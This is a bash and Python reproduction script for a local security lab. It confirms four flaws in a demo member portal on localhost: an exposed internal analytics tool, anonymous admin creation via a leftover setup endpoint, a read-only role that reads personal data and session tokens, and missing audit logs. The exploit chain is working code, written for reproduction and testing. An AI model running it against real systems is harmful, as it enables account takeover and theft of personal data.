#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの層の問題がそれぞれ成立することを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24120}"
TOOL_PORT="${LAB_TOOL_PORT:-24121}"
BASE_URL="http://127.0.0.1:${PORT}"
TOOL_URL="http://127.0.0.1:${TOOL_PORT}"

echo "=== [0] Waiting for readiness (portal ${BASE_URL}/ready, analytics tool ${TOOL_URL}/ready) ==="
wait_for() {
  local url="$1" service="$2"
  for _ in $(seq 1 40); do
    resp="$(curl -fsS -m 2 "${url}/ready" 2>/dev/null || true)"
    if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$service" 2>/dev/null; then
      return 0
    fi
    sleep 1
  done
  return 1
}
if ! wait_for "$BASE_URL" "jusnity-lab-member-portal"; then
  echo "ERROR: jusnity-lab-member-portal did not become ready on ${BASE_URL}" >&2
  exit 1
fi
if ! wait_for "$TOOL_URL" "jusnity-lab-analytics"; then
  echo "FAIL: the internal analytics tool (jusnity-lab-analytics) is not reachable on host port ${TOOL_PORT}" >&2
  exit 1
fi
echo "REPRODUCED Layer 2: internal analytics tool answers directly on ${TOOL_URL} (no gateway in front)."

pre_audit="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM tool.audit_events;")"
if ! [[ "$pre_audit" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read tool.audit_events (got: ${pre_audit})" >&2
  exit 1
fi

MARK="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
INTRUDER="intruder_${MARK}"

echo "=== [1] Layer 1: anonymous admin-account creation through the leftover setup endpoint ==="
echo "=== [3] Layer 3: the read-only role can read every column (contacts, login tokens, view passwords) ==="
python3 - "$TOOL_URL" "$INTRUDER" <<'PY'
import json, sys, urllib.error, urllib.request

base, intruder = sys.argv[1], sys.argv[2]

def call(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, raw

st, body = call("POST", "/api/setup/users", {"username": intruder, "password": "intruder-pass-demo", "role": "admin"})
if st != 200 or body.get("created") != intruder or body.get("role") != "admin":
    sys.exit(f"FAIL: expected anonymous admin creation to succeed on vulnerable main, got {st} {body}")
st, body = call("POST", "/api/session", {"username": intruder, "password": "intruder-pass-demo"})
if st != 200 or body.get("role") != "admin" or not body.get("token"):
    sys.exit(f"FAIL: expected the created account to log in, got {st} {body}")
tok = body["token"]
print(f"REPRODUCED Layer 1: anonymous POST /api/setup/users created admin '{intruder}' and it logged in.")

def rows_of(sql):
    st, body = call("POST", "/api/queries/run", {"sql": sql}, tok)
    if st != 200:
        sys.exit(f"FAIL: expected query to succeed on vulnerable main: {sql!r} -> {st} {body}")
    return json.dumps(body, ensure_ascii=False)

checks = [
    ("SELECT display_name, email, phone, address FROM public.members ORDER BY member_id",
     ["山田 太郎", "taro.yamada@example.invalid", "090-0000-0011", "東京都サンプル区1-1-1"]),
    ("SELECT token FROM public.member_sessions ORDER BY token", ["tok_member_demo_001"]),
    ("SELECT title, view_password FROM public.portfolio_works ORDER BY work_id", ["view-pass-demo-101"]),
    ("SELECT contact_name, email FROM public.inquiries WHERE is_member = false", ["渡辺 次郎", "jiro.watanabe@example.invalid"]),
]
for sql, markers in checks:
    text = rows_of(sql)
    missing = [m for m in markers if m not in text]
    if missing:
        sys.exit(f"FAIL: expected markers {missing} in result of {sql!r}")

# 公式発表の「閲覧のみが可能な設定」に当たる部分：書き込みは main でも権限で拒否される
for sql in ("DELETE FROM public.members WHERE member_id = 1",
            "UPDATE public.members SET plan = 'x' WHERE member_id = 1",
            "INSERT INTO public.member_sessions (token, member_id) VALUES ('tok_x', 1)"):
    st, body = call("POST", "/api/queries/run", {"sql": sql}, tok)
    detail = body.get("detail") if isinstance(body, dict) else None
    if st != 400 or not isinstance(detail, dict) or detail.get("sqlstate") != "42501":
        sys.exit(f"FAIL: expected write to be denied with 42501 (read-only role), got {st} {body}")

st, body = call("GET", "/api/reports/monthly-signups", token=tok)
if st != 200 or body.get("rows") != [{"month": "2026-07", "signups": 2}, {"month": "2026-08", "signups": 3}, {"month": "2026-09", "signups": 1}]:
    sys.exit(f"FAIL: monthly report mismatch {st} {body}")
print("REPRODUCED Layer 3: read-only role returned members' contacts, session tokens, work view passwords and non-member inquiries (writes were denied with 42501).")
PY

echo "=== [4] Layer 4: no audit trail for account creation, login or queries ==="
post_audit="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM tool.audit_events;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected 0 new audit events on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
created_by="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT created_by FROM tool.analytics_users WHERE username = '${INTRUDER}';")"
if [[ "$created_by" != "setup_endpoint" ]]; then
  echo "FAIL: expected the intruder account to remain with created_by=setup_endpoint, got '${created_by}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: new audit events = 0; the unknown account '${INTRUDER}' is only visible by inspecting tool.analytics_users."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
